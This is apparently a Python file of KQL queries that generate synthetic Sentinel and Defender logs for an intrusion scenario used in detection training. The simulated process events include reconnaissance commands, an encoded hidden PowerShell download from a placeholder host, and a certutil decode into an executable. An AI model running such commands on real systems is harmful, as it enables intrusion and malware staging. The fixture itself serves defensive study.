        260.0, "jonas.berg@example.com", "192.0.2.12", "Inbox rule hides or forwards mail", "Write", dynamic({"enabled": false, "severity": "Medium"}), dynamic({"enabled": true, "severity": "Medium"}),
        410.0, "terraform-deploy", "192.0.2.30", "Privileged role assigned outside PIM", "Write", dynamic({"enabled": true, "severity": "Medium"}), dynamic({"enabled": true, "severity": "High"})
    ]
    | project TimeGenerated = T0 - Hours * 1h, OperationName = strcat("Microsoft.SecurityInsights/alertRules/", Verb), SentinelResourceId = Rule, SentinelResourceName = Rule, Status = "Success", Description = iff(Verb == "Delete", "Delete analytics rule.", "Create or update analytics rule."), SentinelResourceType = "Analytic Rule", SentinelResourceKind = "Scheduled", ExtendedProperties = bag_pack("CallerName", Who, "CallerIpAddress", Ip, "ResourceDisplayName", Rule, "OriginalResourceState", tostring(bag_pack("properties", Before)), "UpdatedResourceState", tostring(bag_pack("properties", After))));
"""

# What an audit record did, read from the rule before and after.
RULE_CHANGES = """
let RuleChanges = materialize(SentinelAudit
    | where Status == "Success" and OperationName has "alertRules"
    | extend Info = todynamic(ExtendedProperties)
    | extend Who = tostring(Info.CallerName), Ip = tostring(Info.CallerIpAddress), Rule = coalesce(SentinelResourceName, tostring(Info.ResourceDisplayName)), Before = parse_json(tostring(Info.OriginalResourceState)).properties, After = parse_json(tostring(Info.UpdatedResourceState)).properties
    | extend Change = case(
        OperationName endswith "Delete", "Deleted",
        isempty(tostring(Before)), "Created",
        tobool(Before.enabled) and not(tobool(After.enabled)), "Turned off",
        not(tobool(Before.enabled)) and tobool(After.enabled), "Turned on",
        "Edited"));
"""

# Staff, with the people the story is about.
PEOPLE = r"""
let SamplePeople = materialize(
    range N from 0 to 119 step 1
    | project N, Alias = SamplePerson(N), Department = tostring(dynamic(["Finance","Sales","Engineering","Operations","Legal","Marketing","Support"])[toint(N % 7)]), Job = tostring(dynamic(["Analyst","Manager","Specialist","Lead","Coordinator"])[toint(N % 5)]), Laptop = strcat("LT-", 1000 + N), Home = strcat("198.18.", N, ".", 10 + N % 40), Country = case(N % 11 == 0, "DE", N % 13 == 0, "FR", "GB")
    | union (datatable(N:long, Alias:string, Department:string, Job:string, Laptop:string, Home:string, Country:string)[
        200, "maya.chen", "Finance", "Payroll analyst", "FIN-LT-014", "198.18.200.12", "GB",
        201, "priya.nair", "HR", "HR adviser", "HR-LT-203", "198.18.201.12", "GB",
        202, "tom.reyes", "IT", "Platform engineer", "IT-LT-007", "198.18.202.12", "GB",
        203, "omar.haddad", "Engineering", "Data engineer", "ENG-LT-118", "198.18.203.12", "GB",
        204, "liam.walsh", "Sales", "Account director", "SAL-LT-031", "198.18.204.12", "GB",
        205, "hana.sato", "Legal", "Counsel", "LEG-LT-009", "198.18.205.12", "GB"])
    | extend Upn = strcat(Alias, "@example.com"));
"""

# Thirty days of sign-ins: ordinary days, a password spray, and the one account it opened.
SIGNINS = r"""
let SigninLogs = materialize(
    union
    (SamplePeople
        | mv-expand Day = range(0, 30) to typeof(int)
        | mv-expand Slot = dynamic([8, 13]) to typeof(int)
        | extend Seed = hash(strcat(Alias, Day, Slot), 1000)
        | extend TimeGenerated = startofday(T0) - Day * 1d + Slot * 1h + (Seed % 90) * 1m
        | where dayofweek(TimeGenerated) !in (0d, 6d)
        | extend Travel = Alias == "liam.walsh" and Seed % 3 == 0
        | project TimeGenerated, Upn, IPAddress = iff(Travel, "192.0.2.44", iff(Seed % 5 < 3, "192.0.2.10", Home)), Location = iff(Travel, "US", Country), AppDisplayName = tostring(dynamic(["Microsoft Teams","Office 365 Exchange Online","SharePoint Online","Microsoft 365 app"])[toint(Seed % 4)]), ResultType = case(Seed % 40 == 7, "50126", Seed % 97 == 3, "50074", "0"), Client = "Browser", Risk = "none", Os = iff(Seed % 9 == 0, "iOS", "Windows 11"), Device = Laptop, Managed = true, Agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/143.0"),
    (SamplePeople
        | where N % 3 == 0 or Alias in ("maya.chen", "tom.reyes", "hana.sato")
        | mv-expand Try = dynamic([0, 1]) to typeof(int)
        | extend TimeGenerated = T0 - 201.3h + (hash(strcat(Alias, Try), 40)) * 1m
        | project TimeGenerated, Upn, IPAddress = "203.0.113.77", Location = "NL", AppDisplayName = "Office 365 Exchange Online", ResultType = "50126", Client = "Other clients", Risk = "none", Os = "Linux", Device = "", Managed = false, Agent = "python-requests/2.32"),
    (SamplePeople
        | where N % 4 == 1
        | extend TimeGenerated = T0 - 400h + N * 1m
        | project TimeGenerated, Upn, IPAddress = "198.51.100.201", Location = "BR", AppDisplayName = "Azure Active Directory PowerShell", ResultType = iff(N % 8 == 1, "50053", "50126"), Client = "Other clients", Risk = "none", Os = "", Device = "", Managed = false, Agent = "python-requests/2.32"),
    (datatable(Hours:real, Alias:string, Ip:string, Location:string, App:string, ResultType:string, Risk:string)[
        178.45, "maya.chen", "203.0.113.77", "NL", "Office 365 Exchange Online", "500121", "medium",
        178.42, "maya.chen", "203.0.113.77", "NL", "Office 365 Exchange Online", "500121", "medium",
        178.38, "maya.chen", "203.0.113.77", "NL", "Office 365 Exchange Online", "500121", "medium",
        178.33, "maya.chen", "203.0.113.77", "NL", "Office 365 Exchange Online", "500121", "medium",
        178.2, "maya.chen", "203.0.113.77", "NL", "Office 365 Exchange Online", "0", "high",
        177.7, "maya.chen", "203.0.113.77", "NL", "My Signins", "0", "medium",
        130.6, "maya.chen", "203.0.113.77", "NL", "Office 365 Exchange Online", "0", "medium",
        47.1, "maya.chen", "203.0.113.77", "NL", "SharePoint Online", "0", "medium",
        21.4, "maya.chen", "203.0.113.77", "NL", "Azure VPN", "0", "medium",
        2.9, "tom.reyes", "203.0.113.77", "NL", "Azure Portal", "0", "high",
        62.0, "priya.nair", "198.51.100.140", "RO", "Office 365 Exchange Online", "53003", "medium",
        61.9, "priya.nair", "198.51.100.140", "RO", "Office 365 Exchange Online", "53003", "medium",
        262.0, "omar.haddad", "198.18.90.4", "ES", "Microsoft Teams", "0", "low",
        261.0, "omar.haddad", "198.18.90.4", "ES", "SharePoint Online", "0", "low"
        ]
        | project TimeGenerated = T0 - Hours * 1h, Upn = strcat(Alias, "@example.com"), IPAddress = Ip, Location, AppDisplayName = App, ResultType, Client = "Browser", Risk, Os = "Windows 10", Device = "", Managed = false, Agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/139.0")
    | where TimeGenerated < T0
    | project TimeGenerated, UserPrincipalName = Upn, UserDisplayName = Upn, UserId = Upn, IPAddress, AppDisplayName, ClientAppUsed = Client, ResultType, ResultDescription = case(ResultType == "0", "", ResultType == "50126", "Invalid username or password.", ResultType == "500121", "Authentication failed during strong authentication request.", ResultType == "53003", "Access has been blocked by Conditional Access policies.", ResultType == "50053", "The account is locked.", "Strong authentication is required."), Location, LocationDetails = bag_pack("countryOrRegion", Location), DeviceDetail = bag_pack("displayName", Device, "operatingSystem", Os, "isManaged", Managed), RiskLevelDuringSignIn = Risk, AuthenticationRequirement = "multiFactorAuthentication", ConditionalAccessStatus = iff(ResultType == "53003", "failure", "success"), UserAgent = Agent, AutonomousSystemNumber = iff(IPAddress startswith "203.0.113.", "64500", "64496"));
"""

# Methods, policies, old protocols and applications for the sign-in workbook. Use after SIGNINS with its table renamed.
SIGNIN_DETAIL = r"""
let SampleMethod = (n:long) { tostring(dynamic(["Mobile app notification","Mobile app notification","Mobile app notification","Windows Hello for Business","Windows Hello for Business","FIDO2 security key","Text message","Passwordless phone sign-in","Password","Mobile app notification"])[toint(n % 10)]) };
let SampleSteps = (m:string, claim:bool) { case(m == "Password", '[{"authenticationMethod":"Password","succeeded":true}]', claim, '[{"authenticationMethod":"Previously satisfied","succeeded":true}]', m in ("Windows Hello for Business", "FIDO2 security key", "Passwordless phone sign-in"), strcat('[{"authenticationMethod":"', m, '","succeeded":true}]'), strcat('[{"authenticationMethod":"Password","succeeded":true},{"authenticationMethod":"', m, '","succeeded":true}]')) };
let SamplePolicy = (name:string, grant:string, result:string) { bag_pack("displayName", name, "enforcedGrantControls", pack_array(grant), "result", result) };
let SampleExtra = materialize(union
    (datatable(User:string, Client:string, App:string, Ip:string, Country:string, PerDay:long, Code:string)[
        "scanner-02", "Authenticated SMTP", "Office 365 Exchange Online", "192.0.2.10", "GB", 5, "0",
        "svc-mailsync", "IMAP4", "Office 365 Exchange Online", "198.18.77.20", "GB", 8, "0",
        "meeting-room-4", "Exchange ActiveSync", "Office 365 Exchange Online", "192.0.2.10", "GB", 3, "0",
        "kenji.fischer", "POP3", "Office 365 Exchange Online", "198.18.13.23", "GB", 2, "0",
        "adm-reyes", "Browser", "Azure Portal", "192.0.2.10", "GB", 3, "0",
        "adm-berg", "Browser", "Microsoft Entra admin center", "192.0.2.12", "GB", 2, "0",
        "adm-legacy", "Mobile Apps and Desktop clients", "Azure Active Directory PowerShell", "192.0.2.10", "GB", 1, "0",
        "breakglass-01", "Browser", "Azure Portal", "192.0.2.10", "GB", 0, "0",
        "anna.vogt_partner.example.org#EXT#", "Browser", "SharePoint Online", "198.18.90.11", "DE", 2, "0",
        "luis.ferrer_partner.example.org#EXT#", "Browser", "Microsoft Teams", "198.18.90.12", "ES", 2, "0",
        "ines.costa_supplier.example.net#EXT#", "Browser", "Supplier portal", "198.18.90.13", "PT", 1, "50020"]
        | mv-expand Day = range(0, 29) to typeof(int), Slot = range(0, 7) to typeof(int)
        | mv-expand Slot = range(0, 7) to typeof(int)
        | where Slot < PerDay or (User == "breakglass-01" and Day == 9 and Slot == 0)
        | project TimeGenerated = startofday(T0) - Day * 1d + 7h + Slot * 97m + (hash(strcat(User, Day), 50)) * 1m, Upn = strcat(User, "@example.com"), IPAddress = Ip, Location = Country, AppDisplayName = App, ResultType = Code, Client),
    (SamplePeople | where Department == "Sales"
        | mv-expand Slot = range(0, 4) to typeof(int)
        | project TimeGenerated = T0 - 45h + Slot * 8h + (N % 60) * 1m, Upn, IPAddress = "192.0.2.10", Location = Country, AppDisplayName = "Expenses", ResultType = "50105", Client = "Browser"),
    (SamplePeople | where Department != "Sales" and N % 2 == 0
        | mv-expand Day = range(0, 13) to typeof(int)
        | project TimeGenerated = startofday(T0) - Day * 1d + 10h + (N % 60) * 1m, Upn, IPAddress = "192.0.2.10", Location = Country, AppDisplayName = "Expenses", ResultType = "0", Client = "Browser"),
    (SamplePeople
        | mv-expand Day = range(0, 13) to typeof(int)
        | extend Seed = hash(strcat("code", Alias, Day), 1000)
        | where Seed < 130
        | project TimeGenerated = startofday(T0) - Day * 1d + 8h + (Seed % 90) * 1m, Upn, IPAddress = "192.0.2.10", Location = Country, AppDisplayName = tostring(dynamic(["Microsoft Teams","SharePoint Online","Expenses"])[toint(Seed % 3)]), ResultType = tostring(dynamic(["50140","50140","50055","50074","50076","50072","50058","50097","53000","50173"])[toint(Seed % 10)]), Client = "Browser"));
let SigninLogs = materialize(union
    (PlainSignins | project TimeGenerated, UserPrincipalName, IPAddress, Location, AppDisplayName, ResultType, ClientAppUsed, DeviceDetail, RiskLevelDuringSignIn, UserAgent),
    (SampleExtra | where TimeGenerated < T0 | project TimeGenerated, UserPrincipalName = Upn, IPAddress, Location, AppDisplayName, ResultType, ClientAppUsed = Client, DeviceDetail = bag_pack("displayName", iff(Upn has "#EXT#" or Client !in ("Browser", "Mobile Apps and Desktop clients"), "", "LT"), "operatingSystem", "Windows 11", "isManaged", not(Upn has "#EXT#") and Client in ("Browser", "Mobile Apps and Desktop clients"), "isCompliant", true), RiskLevelDuringSignIn = "none", UserAgent = "")
    | extend N = hash(UserPrincipalName, 1000), Seed = hash(strcat(UserPrincipalName, TimeGenerated), 100), Guest = UserPrincipalName has "#EXT#", Admin = UserPrincipalName startswith "adm-" or UserPrincipalName startswith "tom.reyes" or UserPrincipalName startswith "breakglass", Old = ClientAppUsed !in ("Browser", "Mobile Apps and Desktop clients")
    | extend Method = case(Old or UserPrincipalName startswith "adm-legacy" or UserPrincipalName startswith "breakglass", "Password", UserPrincipalName startswith "adm-reyes", "FIDO2 security key", UserPrincipalName startswith "adm-berg", "Text message", IPAddress == "203.0.113.77", "Mobile app notification", SampleMethod(N))
    | extend Mfa = Method != "Password", Managed = tobool(DeviceDetail.isManaged), Outside = Location in ("BR", "RO", "NL")
    | project TimeGenerated, UserPrincipalName, UserType = iff(Guest, "Guest", "Member"), IPAddress, Location, AppDisplayName, ResourceDisplayName = AppDisplayName, ClientAppUsed, ResultType, ResultDescription = "", DeviceDetail, RiskLevelDuringSignIn, RiskState = iff(RiskLevelDuringSignIn in ("medium", "high"), iff(UserPrincipalName startswith "priya", "remediated", "atRisk"), "none"), RiskEventTypes_V2 = case(RiskLevelDuringSignIn !in ("medium", "high"), "[]", UserPrincipalName startswith "priya", '["leakedCredentials"]', RiskLevelDuringSignIn == "high", '["unfamiliarFeatures","maliciousIPAddress"]', '["unfamiliarFeatures"]'),
        UserAgent, AuthenticationRequirement = iff(Mfa, "multiFactorAuthentication", "singleFactorAuthentication"), AuthenticationDetails = iff(ResultType == "0", SampleSteps(Method, Seed < 55), "[]"),
        ConditionalAccessStatus = case(ResultType == "53003", "failure", ResultType in ("53000"), "failure", Old or UserPrincipalName startswith "adm-legacy" or UserPrincipalName startswith "breakglass" or not(Mfa), "notApplied", "success"),
        ConditionalAccessPolicies = pack_array(
            SamplePolicy("Require MFA for all users", "Mfa", case(Old or not(Mfa), "notApplied", ResultType in ("50074", "50076", "500121"), "failure", "success")),
            SamplePolicy("Block sign-ins from unused countries", "Block", iff(ResultType == "53003", "failure", "notApplied")),
            SamplePolicy("Require compliant device for finance apps", "RequireCompliantDevice", case(ResultType == "53000", "failure", AppDisplayName == "Expenses", "success", "notApplied")),
            SamplePolicy("Block legacy authentication", "Block", iff(Old, "reportOnlyFailure", "reportOnlyNotApplied")),
            SamplePolicy("Require phishing-resistant MFA for administrators", "AuthenticationStrength", case(not(Admin), "reportOnlyNotApplied", Method == "FIDO2 security key", "reportOnlySuccess", "reportOnlyInterrupted")),
            SamplePolicy("Require managed device for Microsoft 365", "RequireCompliantDevice", case(AppDisplayName !in ("Microsoft Teams", "SharePoint Online", "Office 365 Exchange Online"), "reportOnlyNotApplied", Managed, "reportOnlySuccess", "reportOnlyFailure")),
            SamplePolicy("Require MFA for Azure management", "Mfa", case(AppDisplayName !in ("Azure Portal", "Microsoft Entra admin center"), "reportOnlyNotApplied", "reportOnlySuccess")),
            SamplePolicy("Block device code flow", "Block", "reportOnlyNotApplied")));
let AADNonInteractiveUserSignInLogs = SigninLogs | where 1 == 0 | extend DeviceDetail = tostring(DeviceDetail), ConditionalAccessPolicies = tostring(ConditionalAccessPolicies);
let AADServicePrincipalSignInLogs = materialize(datatable(App:string, Credential:string, Resource:string, Ip:string, Country:string, From:real, To:real, Every:real, Code:string)[
        "Reporting connector", "clientSecret", "Microsoft Graph", "198.18.77.30", "GB", 720, 3, 6, "0",
        "Reporting connector", "clientSecret", "Microsoft Graph", "203.0.113.77", "NL", 2.4, 0.2, 0.4, "0",
        "Ticket sync", "clientSecret", "Microsoft Graph", "198.18.77.31", "GB", 720, 6, 4, "0",
        "Ticket sync", "clientSecret", "Microsoft Graph", "198.18.77.31", "GB", 6, 0, 0.5, "7000222",
        "terraform-deploy", "federatedIdentityCredential", "Windows Azure Service Management API", "198.18.77.40", "GB", 700, 2, 24, "0",
        "Backup agent", "certificate", "Azure Storage", "192.0.2.21", "GB", 720, 0, 3, "0",
        "HR export", "clientSecret", "Microsoft Graph", "192.0.2.22", "GB", 720, 0, 24, "7000215",
        "Payroll interface", "certificate", "Microsoft Graph", "192.0.2.23", "GB", 720, 1, 12, "0",
        "Service health monitor", "clientSecret", "Azure Monitor", "192.0.2.24", "GB", 720, 0, 2, "0"]
    | mv-expand Hour = range(To, From, Every) to typeof(real)
    | project TimeGenerated = T0 - Hour * 1h, ServicePrincipalName = App, AppId = App, ServicePrincipalId = App, ResourceDisplayName = Resource, ResultType = Code, IPAddress = Ip, Location = Country, ClientCredentialType = Credential, ServicePrincipalCredentialKeyId = App);
let IdentityInfo = datatable(TimeGenerated:datetime, AccountUPN:string, AccountDisplayName:string, AssignedRoles:dynamic, IsAccountEnabled:bool)[
    datetime(2026-01-01), "tom.reyes@example.com", "tom reyes", dynamic(["Global Administrator"]), true, datetime(2026-01-01), "adm-reyes@example.com", "adm reyes", dynamic(["Global Administrator"]), true, datetime(2026-01-01), "adm-berg@example.com", "adm berg", dynamic(["Security Administrator"]), true,
    datetime(2026-01-01), "adm-legacy@example.com", "adm legacy", dynamic(["Exchange Administrator"]), true, datetime(2026-01-01), "breakglass-01@example.com", "breakglass 01", dynamic(["Global Administrator"]), true]
    | extend TimeGenerated = T0 - 1d;
"""

# Directory changes: everyday ones, and those the intruder made.
DIRECTORY = r"""
let AuditLogs = materialize(
    union
    (SamplePeople
        | where N < 120 and N % 2 == 0
        | extend TimeGenerated = T0 - (hash(strcat("audit", Alias), 700)) * 1h, OperationName = tostring(dynamic(["User registered security info","Reset password (self-service)","Register device","Add member to group"])[toint(hash(strcat("op", Alias), 4))])
        | project TimeGenerated, OperationName, Category = "UserManagement", Actor = Upn, Ip = Home, Target = Upn, Extra = ""),
    (datatable(Hours:real, OperationName:string, Category:string, Alias:string, Ip:string, Target:string, Extra:string)[
        177.6, "User registered security info", "UserManagement", "maya.chen", "203.0.113.77", "maya.chen@example.com", "Authenticator app",
        176.9, "Consent to application", "ApplicationManagement", "maya.chen", "203.0.113.77", "Mail Backup Pro", "Mail.ReadWrite Mail.Send offline_access",
        2.2, "Add member to role", "RoleManagement", "tom.reyes", "203.0.113.77", "svc-report@example.com", "Global Administrator",
        2.6, "Add service principal credentials", "ApplicationManagement", "tom.reyes", "203.0.113.77", "Reporting connector", "Client secret",
        26.0, "Add member to role", "RoleManagement", "tom.reyes", "198.18.202.12", "hugo.dubois@example.com", "Security Reader",
        75.0, "Add conditional access policy", "Policy", "tom.reyes", "198.18.202.12", "Block legacy authentication", "",
        99.0, "Update conditional access policy", "Policy", "tom.reyes", "198.18.202.12", "Require MFA for all users", "excludeGroups"
        ]
        | project TimeGenerated = T0 - Hours * 1h, OperationName, Category, Actor = strcat(Alias, "@example.com"), Ip, Target, Extra)
    | project TimeGenerated, OperationName, Category, Result = "success", InitiatedBy = bag_pack("user", bag_pack("userPrincipalName", Actor, "ipAddress", Ip)), TargetResources = pack_array(bag_pack("userPrincipalName", iff(Target has "@", Target, ""), "displayName", Target, "modifiedProperties", iff(OperationName has "role", pack_array(bag_pack("displayName", "Role.DisplayName", "newValue", strcat("\"", Extra, "\""))), iff(OperationName startswith "Consent", pack_array(bag_pack("displayName", "ConsentAction.Permissions", "newValue", Extra)), dynamic([]))))), AdditionalDetails = pack_array(bag_pack("key", "Detail", "value", Extra)), CorrelationId = "");
"""

# Mail and file activity: a steady trickle, one hidden inbox rule and one large download.
OFFICE = r"""
let OfficeActivity = materialize(
    union
    (SamplePeople
        | mv-expand Day = range(0, 30) to typeof(int)
        | mv-expand Slot = dynamic([9, 11, 15]) to typeof(int)
        | extend Seed = hash(strcat("file", Alias, Day, Slot), 1000)
        | extend TimeGenerated = startofday(T0) - Day * 1d + Slot * 1h + (Seed % 100) * 1m
        | where dayofweek(TimeGenerated) !in (0d, 6d)
        | project TimeGenerated, UserId = Upn, Operation = iff(Seed % 3 == 0, "FileDownloaded", "FileAccessed"), OfficeWorkload = "SharePoint", ClientIP = iff(Seed % 5 < 3, "192.0.2.10", Home), SourceFileName = strcat(tostring(dynamic(["Plan","Budget","Notes","Forecast","Contract"])[toint(Seed % 5)]), "-", Seed, ".docx"), Site = Department, Parameters = ""),
    (range F from 1 to 412 step 1
        | project TimeGenerated = T0 - 46.8h + F * 4s, UserId = "maya.chen@example.com", Operation = "FileDownloaded", OfficeWorkload = "SharePoint", ClientIP = "203.0.113.77", SourceFileName = case(F == 1, "Payroll-2026.xlsx", F % 3 == 0, strcat("Payslips-", F, ".pdf"), strcat("Supplier-", F, ".xlsx")), Site = "Finance", Parameters = ""),
    (range F from 1 to 160 step 1
        | project TimeGenerated = T0 - 262h + F * 9s, UserId = "omar.haddad@example.com", Operation = "FileDownloaded", OfficeWorkload = "SharePoint", ClientIP = "198.18.203.12", SourceFileName = strcat("Dataset-", F, ".csv"), Site = "Engineering", Parameters = ""),
    (datatable(Hours:real, Alias:string, Operation:string, Ip:string, Parameters:string)[
        130.4, "maya.chen", "New-InboxRule", "203.0.113.77", "[{\"Name\":\"Name\",\"Value\":\".\"},{\"Name\":\"SubjectOrBodyContainsWords\",\"Value\":\"payroll;invoice;security alert\"},{\"Name\":\"DeleteMessage\",\"Value\":\"True\"}]",
        330.0, "hugo.dubois", "New-InboxRule", "198.18.7.17", "[{\"Name\":\"Name\",\"Value\":\"Newsletters\"},{\"Name\":\"MoveToFolder\",\"Value\":\"News\"}]",
        505.0, "liam.walsh", "New-InboxRule", "198.18.204.12", "[{\"Name\":\"Name\",\"Value\":\"Travel\"},{\"Name\":\"MoveToFolder\",\"Value\":\"Trips\"}]"
        ]
        | project TimeGenerated = T0 - Hours * 1h, UserId = strcat(Alias, "@example.com"), Operation, OfficeWorkload = "Exchange", ClientIP = Ip, SourceFileName = "", Site = "", Parameters)
    | where TimeGenerated < T0
    | project TimeGenerated, UserId, Operation, OfficeWorkload, ClientIP, OfficeObjectId = iff(isempty(SourceFileName), Operation, strcat("https://example.sharepoint.com/sites/", Site, "/Shared Documents/", SourceFileName)), SourceFileName, Parameters, ResultStatus = "Succeeded");
"""

# Devices: a laptop for everybody, forty servers and the machines in the story.
DEVICES = r"""
let SampleDevices = materialize(
    union
    (SamplePeople | project DeviceName = tolower(Laptop), Person = Alias, Group = "Workstations", Os = case(N % 9 == 4 and N < 120, "macOS", N % 10 == 3 and N < 120, "Windows10", "Windows11"), Type = "Workstation", N),
    (range N from 0 to 39 step 1 | project DeviceName = strcat("srv-", 100 + N), Person = "svc-monitor", Group = "Servers", Os = iff(N % 6 == 5, "Linux", iff(N % 4 == 0, "WindowsServer2019", "WindowsServer2022")), Type = "Server", N = 300 + N),
    (datatable(DeviceName:string, Person:string, Group:string, Os:string, Type:string, N:long)[
        "fin-sql-02", "svc-sql", "Servers", "WindowsServer2019", "Server", 400,
        "bkp-01", "svc-backup", "Servers", "WindowsServer2022", "Server", 401,
        "scan-01", "svc-scan", "Servers", "Linux", "Server", 402,
        "dc-01", "svc-monitor", "Domain controllers", "WindowsServer2022", "Server", 403,
        "dc-02", "svc-monitor", "Domain controllers", "WindowsServer2022", "Server", 404])
    | extend DeviceId = substring(hash_sha1(DeviceName), 0, 40));
let DeviceInfo = materialize(
    union
    (SampleDevices
        | mv-expand Day = range(0, 13) to typeof(int)
        | extend Silent = (N in (17, 58) and Day < 9) or (N == 312 and Day < 3)
        | extend Health = case(Silent, "Inactive", N in (33, 71), "ImpairedCommunication", N == 321, "NoSensorData", "Active")
        | extend Old = N % 23 == 6
        | project TimeGenerated = T0 - Day * 1d - (N % 60) * 1m, DeviceId, DeviceName, DeviceType = Type, DeviceCategory = "Endpoint", OSPlatform = Os, OSVersionInfo = iff(Os startswith "Windows1", "25H2", ""), ClientVersion = iff(Old, "10.8735.26100.5074", "10.8840.26200.7462"), OnboardingStatus = "Onboarded", SensorHealthState = Health, ExposureLevel = case(N % 17 == 2, "High", N % 5 == 1, "Medium", "Low"), IsInternetFacing = N in (304, 319), PublicIP = "192.0.2.10", MachineGroup = Group, LoggedOnUsers = tostring(pack_array(bag_pack("UserName", Person)))),
    (range N from 1 to 9 step 1
        | project TimeGenerated = T0 - N * 1h, DeviceId = hash_sha1(strcat("new", N)), DeviceName = case(N <= 4, strcat("desktop-", 7000 + N * 37), N <= 7, strcat("lab-vm-", N), strcat("print-", N)), DeviceType = case(N <= 4, "Workstation", N <= 7, "Server", "Printer"), DeviceCategory = iff(N <= 7, "Endpoint", "IoT"), OSPlatform = case(N <= 4, "Windows10", N <= 7, "Linux", ""), OSVersionInfo = "", ClientVersion = "", OnboardingStatus = iff(N <= 7, "Can be onboarded", "Unsupported"), SensorHealthState = "", ExposureLevel = "", IsInternetFacing = false, PublicIP = "", MachineGroup = "", LoggedOnUsers = "")
    | extend LoggedOnUsers = todynamic(LoggedOnUsers));
"""

# What ran, what it talked to and who signed in, with the intruder's steps on fin-sql-02 and a blocked attempt on hr-lt-203.
ENDPOINT = r"""
let SampleStart = T0 - 20.9h;
let DeviceProcessEvents = materialize(
    union
    (SampleDevices
        | where Os startswith "Windows"
        | mv-expand Day = range(0, iff(DeviceName == "fin-sql-02", 39, 13)) to typeof(int)
        | mv-expand Kind = range(0, 5) to typeof(int)
        | where hash(strcat(DeviceName, Day, Kind, "run"), 100) < iff(Type == "Server", 45, 70)
        | extend Row = iff(Type == "Server", 6 + Kind, Kind)
        | extend Spec = dynamic([
            ["msedge.exe","C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe","\"msedge.exe\" --profile-directory=Default","explorer.exe","Microsoft Corporation"],
            ["EXCEL.EXE","C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE","\"EXCEL.EXE\" /dde","explorer.exe","Microsoft Corporation"],
            ["OUTLOOK.EXE","C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE","\"OUTLOOK.EXE\"","explorer.exe","Microsoft Corporation"],
            ["ms-teams.exe","C:\\Program Files\\WindowsApps\\MSTeams\\ms-teams.exe","\"ms-teams.exe\"","explorer.exe","Microsoft Corporation"],
            ["powershell.exe","C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","powershell.exe -File C:\\IT\\inventory.ps1","svchost.exe","Microsoft Corporation"],
            ["svchost.exe","C:\\Windows\\System32\\svchost.exe","svchost.exe -k netsvcs","services.exe","Microsoft Corporation"],
            ["sqlservr.exe","C:\\Program Files\\Microsoft SQL Server\\Binn\\sqlservr.exe","\"sqlservr.exe\" -sMSSQLSERVER","services.exe","Microsoft Corporation"],
            ["healthagent.exe","C:\\Program Files\\Contoso Health\\healthagent.exe","healthagent.exe --interval 60","services.exe","Contoso Health"],
            ["svchost.exe","C:\\Windows\\System32\\svchost.exe","svchost.exe -k netsvcs","services.exe","Microsoft Corporation"],
            ["powershell.exe","C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","powershell.exe -File C:\\IT\\patch.ps1","svchost.exe","Microsoft Corporation"],
            ["w3wp.exe","C:\\Windows\\System32\\inetsrv\\w3wp.exe","w3wp.exe -ap DefaultAppPool","svchost.exe","Microsoft Corporation"],
            ["cmd.exe","C:\\Windows\\System32\\cmd.exe","cmd.exe /c C:\\IT\\rotate-logs.cmd","svchost.exe","Microsoft Corporation"]])[Row]
        | extend TimeGenerated = T0 - Day * 1d - (hash(strcat(DeviceName, Day, Kind), 1300)) * 1m
        | project TimeGenerated, DeviceName, FileName = tostring(Spec[0]), FolderPath = tostring(Spec[1]), ProcessCommandLine = tostring(Spec[2]), ProcessId = tolong(4000 + hash(strcat(DeviceName, Day, Kind, "pid"), 9000)), AccountName = iff(Type == "Server", "system", Person), InitiatingProcessFileName = tostring(Spec[3]), InitiatingProcessCommandLine = tostring(Spec[3]), InitiatingProcessId = tolong(700 + Row), InitiatingProcessParentFileName = "wininit.exe", InitiatingProcessParentId = tolong(500), ProcessVersionInfoCompanyName = tostring(Spec[4])),
    (datatable(Minute:real, DeviceName:string, FileName:string, FolderPath:string, ProcessCommandLine:string, ProcessId:long, AccountName:string, InitiatingProcessFileName:string, InitiatingProcessId:long, InitiatingProcessParentFileName:string, InitiatingProcessParentId:long, Company:string)[
        0.0, "fin-sql-02", "WmiPrvSE.exe", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "WmiPrvSE.exe -secured -Embedding", 6120, "network service", "svchost.exe", 912, "services.exe", 640, "Microsoft Corporation",
        0.2, "fin-sql-02", "cmd.exe", "C:\\Windows\\System32\\cmd.exe", "cmd.exe /Q /c whoami /groups", 6312, "maya.chen", "WmiPrvSE.exe", 6120, "svchost.exe", 912, "Microsoft Corporation",
        0.3, "fin-sql-02", "whoami.exe", "C:\\Windows\\System32\\whoami.exe", "whoami /groups", 6340, "maya.chen", "cmd.exe", 6312, "WmiPrvSE.exe", 6120, "Microsoft Corporation",
        1.4, "fin-sql-02", "net.exe", "C:\\Windows\\System32\\net.exe", "net group \"Domain Admins\" /domain", 6402, "maya.chen", "cmd.exe", 6312, "WmiPrvSE.exe", 6120, "Microsoft Corporation",
        2.1, "fin-sql-02", "nltest.exe", "C:\\Windows\\System32\\nltest.exe", "nltest /domain_trusts", 6417, "maya.chen", "cmd.exe", 6312, "WmiPrvSE.exe", 6120, "Microsoft Corporation",
        4.0, "fin-sql-02", "powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -nop -w hidden -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcABzADoALwAvAGMAZABuAC4AZQB4AGEAbQBwAGwAZQAuAG4AZQB0AC8AdQAuAGQAYQB0ACAALQBPAHUAdABGAGkAbABlACAAQwA6AFwAUAByAG8AZwByAGEAbQBEAGEAdABhAFwAdQAuAGQAYQB0AA==", 6533, "maya.chen", "cmd.exe", 6312, "WmiPrvSE.exe", 6120, "Microsoft Corporation",
        4.6, "fin-sql-02", "certutil.exe", "C:\\Windows\\System32\\certutil.exe", "certutil -decode C:\\ProgramData\\u.dat C:\\ProgramData\\updater.exe", 6610, "maya.chen", "powershell.exe", 6533, "cmd.exe", 6312, "Microsoft Corporation",
